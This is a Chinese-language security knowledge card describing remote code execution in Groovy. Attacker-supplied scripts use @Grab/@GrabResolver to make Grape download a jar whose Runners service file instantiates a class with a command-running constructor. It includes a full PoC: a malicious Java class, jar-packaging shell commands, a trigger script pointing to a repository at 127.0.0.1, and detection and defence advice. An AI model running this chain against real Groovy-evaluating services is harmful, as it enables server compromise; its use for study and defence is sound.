---
id: web-java-classloader-groovy-grab-grape-runners-jar-rce
title: Groovy @Grab/@GrabResolver 经 Grape 拉取远程恶意 jar：META-INF/services/org.codehaus.groovy.plugins.Runners 列出的类被实例化执行构造器
type: scenario
domain: web
path: web/java/classloader
technique: groovy-grab-grape-plugin-runners-jar-rce
aliases:
- Groovy @Grab 远程 jar 加载
- Grape 依赖加载 RCE
- '@GrabResolver 恶意仓库'
- META-INF/services/org.codehaus.groovy.plugins.Runners
- Groovy 编译期下载 jar 执行
tags:
- java
- groovy
- grape
- grab
- classloader
- spi
- dependency
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V788
  verified_at: '2026-11-14T22:20:41+08:00'
  notes: 已对照原文与图04核对：断点停在 Grape.processOtherServices，f=C:\Users\H\groovy\grapes\Poc\EvilJar\jars\EvilJar-0.jar，pluginRunners 条目为 META-INF/services/org.codehaus.groovy.plugins.Runners，与卡内 Grape 下载缓存路径、processRunners SPI 实例化描述一致；@GrabConfig(disableChecksums=true)+@GrabResolver+@Grab 触发与 ivy 依赖前提、Poc 构造器与打包步骤均与原文一致。未验证点：原文只断点验证 jar 下载与 Runners 服务文件处理，未截图 Poc 构造器执行 calc（卡内 confidence medium 已如实标注）；未本机复跑；frontmatter 无 sources/source_url；无受影响版本，affected_versions 留空。
---

## 一句话结论

当应用把用户可控的 Groovy 脚本交给 `parseClass`/`evaluate` 编译、且 classpath 中有 Groovy Grape（Ivy）时，脚本里的 `@GrabConfig(disableChecksums=true)` + `@GrabResolver(root=攻击者地址)` + `@Grab(group,module,version)` 会让 Grape 从攻击者仓库下载 jar 到本地缓存，随后 `processOtherServices` 读取 jar 内 `META-INF/services/org.codehaus.groovy.plugins.Runners` 并实例化其中列出的类——恶意类的构造器在加载时执行任意命令。

## 原理

- Grape 是 Groovy 内建的动态依赖管理器：编译期遇到 `@Grab` 注解时，通过 Ivy 解析并下载 `group/module/version` 对应的 `module-version.jar`，默认缓存到 `~/.groovy/grapes`。
- `@GrabResolver(name, root)` 指定自定义仓库根地址，`@GrabConfig(disableChecksums=true)` 关闭校验和验证，因此攻击者可以提供任意内容的 jar，不会被完整性校验拦截。
- 下载后 `groovy.grape.Grape` 的 `processOtherServices`（`processRunners`）会读取 jar 中的 `META-INF/services/org.codehaus.groovy.plugins.Runners` 服务文件，把其中列出的类名按 SPI 机制实例化；该类构造器中的代码因此在脚本编译/加载阶段执行（原文断点停在 `Grapevly.processOtherServices`，可看到加载的 `EvilJar-0.jar` 与 `META-INF/services/org.codehaus.groovy.plugins.Runners`）。
- 该机制还需要 classpath 中存在 `org.apache.ivy`（原文提示缺少 ivy 会报错），这是启用 Grape 依赖解析的常见前提。
- 与普通「上传类/反序列化」不同，整条链的入口只是一个 Groovy 脚本注解，不需要应用另行提供上传或反序列化点；但要求脚本能执行且目标可出网访问攻击者仓库。

## 触发条件

- 应用编译执行用户可控 Groovy 脚本（`GroovyShell`/`GroovyClassLoader.parseClass`/`evaluate` 等），且允许注解（沙箱未禁用 `@Grab` 类注解或注解处理）。
- classpath 含 Groovy 与 Ivy（`org.apache.ivy`），Grape 可用。
- 目标可出网访问攻击者的 HTTP 仓库；`~/.groovy/grapes` 可写（默认用户目录可写）。
- 攻击者能构造 jar 与服务文件并托管在 `group/module/version/` 目录结构下。

## 利用步骤

1. 编写恶意类（构造器即命令执行）：
   ```java
   public class Poc {
       Poc() throws Exception { Runtime.getRuntime().exec("calc"); }
   }
   ```
2. 编译并打包：`javac Poc.java`；`mkdir -p META-INF/services/`；`echo Poc > META-INF/services/org.codehaus.groovy.plugins.Runners`；`jar cvf module-version.jar Poc.class META-INF/`。
3. 按 Grape 约定布置仓库：`mkdir -p group/module/version/` 并把 jar 放入，开启 HTTP 服务。
4. 提交脚本触发：
   ```groovy
   this.class.classLoader.parseClass("""
       @GrabConfig(disableChecksums=true)
       @GrabResolver(name="Poc", root="http://127.0.0.1:8888/")
       @Grab(group="Poc", module="EvilJar", version="0")
       import java.lang.String
   """);
   ```
5. Grape 下载 jar → 处理 Runners 服务文件 → 实例化 `Poc` → 构造器命令执行。

## PoC

```groovy
// 触发脚本
this.class.classLoader.parseClass("""
    @GrabConfig(disableChecksums=true)
    @GrabResolver(name="Poc", root="http://127.0.0.1:8888/")
    @Grab(group="Poc", module="EvilJar", version="0")
    import java.lang.String
""");
```

```java
// 恶意类：构造器执行命令
public class Poc {
    Poc() throws Exception { Runtime.getRuntime().exec("calc"); }
}
```

```bash
# 打包与仓库布置
javac Poc.java
mkdir -p META-INF/services/
echo Poc > META-INF/services/org.codehaus.groovy.plugins.Runners
jar cvf module-version.jar Poc.class META-INF/
mkdir -p group/module/version/
mv module-version.jar group/module/version/
# 在仓库根目录开启 HTTP 服务后，由脚本触发下载
```

```text
# 预期：Grape 下载 EvilJar 后实例化 Poc，构造器执行 calc
# 原文断点验证了 processOtherServices 加载 EvilJar-0.jar 与 Runners 服务文件
```

## 变体与关联

- 变体：`@GrabResolver` 指向内网可控仓库或可劫持的镜像源；若校验和未关闭，需要仓库中提供匹配的 checksum 或寻找校验绕过。
- 变体：同一编译期通道的另一注解为 `@ASTTest`，见 [[binary-pwn-sandbox-escape-groovy-asttest-compiletime-assert]]。
- 关联：[[web-java-classloader-servletcontainerinitializer-spi-backdoor]]、[[web-java-classloader-charsetprovider-spi-accept-rce]]（SPI 服务文件实例化模式）、[[web-java-deser-ngrinder-github-validate-snakeyaml]]（远程 jar/脚本加载类链）。

## 检测与防御

- 防御：Groovy 沙箱/脚本策略禁用 `@Grab`、`@GrabResolver`、`@GrabConfig` 等注解与 Ivy 依赖解析；权威做法是不让用户脚本参与编译期注解处理。
- 防御：限制 Web 进程出站，禁止访问任意外部/内网仓库；只允许受信仓库并保留校验和验证。
- 检测：监控 `~/.groovy/grapes` 新增 jar、编译期异常的 HTTP 下载与外部地址访问、`processOtherServices`/SPI 实例化行为；审计脚本中的 `Grab` 关键字（及 Base64/字节编码变形）。
